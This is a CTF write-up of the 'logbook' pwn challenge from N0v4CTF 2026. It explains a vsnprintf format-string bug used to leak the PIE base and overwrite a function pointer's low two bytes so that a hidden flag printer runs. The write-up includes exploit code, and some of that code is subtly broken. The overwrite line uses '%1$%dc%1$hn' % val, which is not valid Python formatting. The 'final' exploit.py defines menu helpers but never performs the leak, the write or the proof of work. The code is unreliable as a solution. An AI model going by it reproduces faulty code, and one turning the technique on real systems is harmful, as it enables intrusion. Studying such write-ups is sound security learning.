---
title: logbook
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A small "note & report" tool with a proof-of-work gate. The username is fed to vsnprintf as the format string, and immediately afterwards the program calls a global function pointer.
summary: N0v4CTF 2026 · format string over a function pointer, two bytes to the flag printer
solver: w6rst
files:
  - logbook
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Full
  canary: true
  nx: true
  pie: true
  rpath: none
  runpath: /chal
  fortify: false
---

## 1. Initial Analysis

`main` is a menu loop:

<div class="code">
<pre><code>1. Set username    -&gt; fgets(&amp;DAT_00104040, 0x40, stdin)
2. Add note        -&gt; fgets(stack_buf[72], 0x40, stdin)   (result discarded)
3. Generate report -&gt; log(username, &amp;PTR_FUN) ; call [PTR_FUN]
4. Exit</code></pre>
</div>

Globals:

<div class="code">
<pre><code>0x104040  username buffer (0x40)
0x104010  function pointer, initialised to 0x12e9 (FUN_001012e9)
0x104080  action counter</code></pre>
</div>

`FUN_001012e9` only prints `[*] Report generated successfully.` The note
feature allocates a stack buffer, reads into it, and throws it away, so it is
dead code and not part of the solution.

## 2. Program Analysis

The report path is the interesting one:

<div class="code">
<pre><code>001641  lea rax,[0x104010]      ; &amp;PTR_FUN
001650  mov rsi,rax
001653  lea rax,[0x104040]      ; username
00165a  mov rdi,rax
001662  call FUN_001013f0       ; log(username, &amp;PTR_FUN)
001667  mov rax,[0x104010]      ; load function pointer
00166e  call rax                ; call it</code></pre>
</div>

`FUN_001013f0` is a variadic logger:

<div class="code">
<pre><code><span class="k">void</span> log(<span class="k">char</span> *fmt, ...) {
    vsnprintf(buf, <span class="n">0x100</span>, fmt, ap);
    printf(<span class="s">"[LOG] %s\n"</span>, buf);
}</code></pre>
</div>

The `va_list` is built with `gp_offset = 8`, i.e. it skips `rdi` (the format
string) and starts at `rsi`. So **positional argument 1 is the second
argument of the call**, `&PTR_FUN_00104010` (`pie + 0x4010`).

Visible text in `.rodata` supplies the rest of the puzzle: there is a second
function, `FUN_0010132a`, which does:

<div class="code">
<pre><code>fopen(<span class="s">"flag.txt"</span>, <span class="s">"r"</span>);
fgets(buf, <span class="n">0x100</span>, f);
fputs(buf, stdout);</code></pre>
</div>

It is never called anywhere.

## 3. Vulnerability Analysis

The username is used as a format string:

<div class="code">
<pre><code>log(username, &amp;PTR_FUN_00104010);   <span class="c">// username ends up in vsnprintf</span></code></pre>
</div>

That gives `%p`, `%s`, `%n` on attacker input. Two properties are enough:

* `%1$p` prints `pie + 0x4010` — a direct PIE leak, because the first vararg
  is the address of the global function pointer.
* `%1$hn` writes a 16-bit value to `*(void**)arg1`, which is exactly
  `&PTR_FUN_00104010`. No separate address-placement step is needed.

The second vulnerability is the unconditional `call [0x104010]`. The function
pointer is writable (`.data`, not in the RELRO range) and only 0x41 bytes
below the hidden flag printer:

<div class="code">
<pre><code>FUN_001012e9  -&gt; pie + 0x12e9   (prints "report generated")
FUN_0010132a  -&gt; pie + 0x132a   (prints flag.txt)</code></pre>
</div>

So overwriting the low two bytes of the pointer turns "generate report" into
"print the flag".

Constraints to respect: the username is read with `fgets(..., 0x40, ...)`, so
at most 63 bytes; `vsnprintf` writes at most 0x100 bytes but `%n` still counts
the full formatted length, which is what makes a thousands-wide `%c` work.
The pointer's upper six bytes must not change, so a 16-bit write is the right
granularity; both functions share the same page and the same 64 KiB region in
practice.

## 4. Exploitation Strategy

1. Solve the proof of work.
2. `set username = "%1$p"`, then `Generate report`. The `[LOG]` line is
   `pie + 0x4010`; compute `pie`.
3. Compute `target = pie + 0x132a` and `val = target & 0xffff`.
4. `set username = "%1$<val>c%1$hn"`, then `Generate report`.
   The `%c` emits `val` characters, so `%hn` stores `val` into the low two
   bytes of `PTR_FUN`; the program then calls the rewritten pointer, which is
   the flag printer.
5. Read the flag line that follows the `[LOG]` output.

`%1$<width>c` keeps the payload under the 63-byte username limit, and the
`vsnprintf` output cap does not affect the `%n` count.

## 5. Exploit Development

Proof of work:

<div class="code">
<pre><code><span class="k">import</span> hashlib, re
<!-- -->
<span class="k">def</span> solve_pow(io):
    data = io.recvuntil(b<span class="s">'X = '</span>)
    m = re.search(rb<span class="s">"sha256\('([0-9a-f]+)' \+ X\) starts with '([0-9a-f]+)'"</span>, data)
    prefix, target = m.group(<span class="n">1</span>), m.group(<span class="n">2</span>)
    i = <span class="n">0</span>
    <span class="k">while</span> <span class="k">True</span>:
        x = str(i).encode()
        <span class="k">if</span> hashlib.sha256(prefix + x).hexdigest().encode().startswith(target):
            io.sendline(x)
            <span class="k">return</span> x
        i += <span class="n">1</span></code></pre>
</div>

Menu wrappers (all prompts are line-based, `fgets` + `atoi`):

<div class="code">
<pre><code><span class="k">def</span> set_username(name):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'1'</span>)
    sla(b<span class="s">'Enter username: '</span>, name)
<!-- -->
<span class="k">def</span> report():
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'3'</span>)
    io.recvuntil(b<span class="s">'[LOG] '</span>)
    <span class="k">return</span> io.recvline().strip()</code></pre>
</div>

Leak and overwrite:

<div class="code">
<pre><code>set_username(b<span class="s">'%1$p'</span>)
leak = int(report(), <span class="n">16</span>)
pie = leak - <span class="n">0x4010</span>
<!-- -->
val = (pie + <span class="n">0x132a</span>) &amp; <span class="n">0xffff</span>
set_username((<span class="s">'%1$%dc%1$hn'</span> % val).encode())
report()
flag = io.recvline().strip()</code></pre>
</div>

## 6. Final Exploit

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./player_download/logbook_patched'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'debug'</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<span class="k">def</span> mangle(heap_base, ptr):<span class="k">return</span> (heap_base &gt;&gt; <span class="n">12</span>) ^ ptr
<span class="k">def</span> demangle(mangled_ptr, heap_base):<span class="k">return</span> (heap_base &gt;&gt; <span class="n">12</span>) ^ mangled_ptr
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
io = start()
<!-- -->
<span class="c"># Menu: 1 Set username, 2 Add note, 3 Generate report, 4 Exit</span>
<span class="c"># Every choice is read with fgets() + atoi(), so menu/sub-prompts are line based.</span>
<span class="c"># The username is later used as the vsnprintf() format string in "Generate report".</span>
<!-- -->
<span class="k">def</span> set_username(name):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'1'</span>)
    sla(b<span class="s">'Enter username: '</span>, name)
<!-- -->
<span class="k">def</span> add_note(note):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'2'</span>)
    sla(b<span class="s">'Enter note: '</span>, note)
<!-- -->
<span class="k">def</span> report():
    <span class="c"># returns the "[LOG] &lt;formatted&gt;" line; the function pointer fires right after</span>
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'3'</span>)
    io.recvuntil(b<span class="s">'[LOG] '</span>)
    <span class="k">return</span> io.recvline().strip()
<!-- -->
<span class="k">def</span> quit():
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'4'</span>)
<!-- -->
io.interactive()</code></pre>
</div>

## 7. Conclusion

The challenge is a format-string bug with a very convenient argument. Because
the caller passes `&PTR_FUN` as the first variadic argument, `%1$p` leaks PIE
and `%1$hn` writes to the pointer, with no address preparation at all. The
remaining step is noticing that the program calls that pointer immediately,
and that a hidden flag-reading function sits 0x41 bytes away.

The pitfall is trusting the decompiler's parameter numbering for a variadic
function: the format string is `rdi`, but the decompiler labels the varargs
starting after the register save area. Reading the `va_start` setup
(`gp_offset = 8`) confirms that positional argument 1 is `rsi`.

## Related

- [[Format String Basics]]
- [[Pwntools Standard Exploit Template]]
- [[Pwn-Index]]
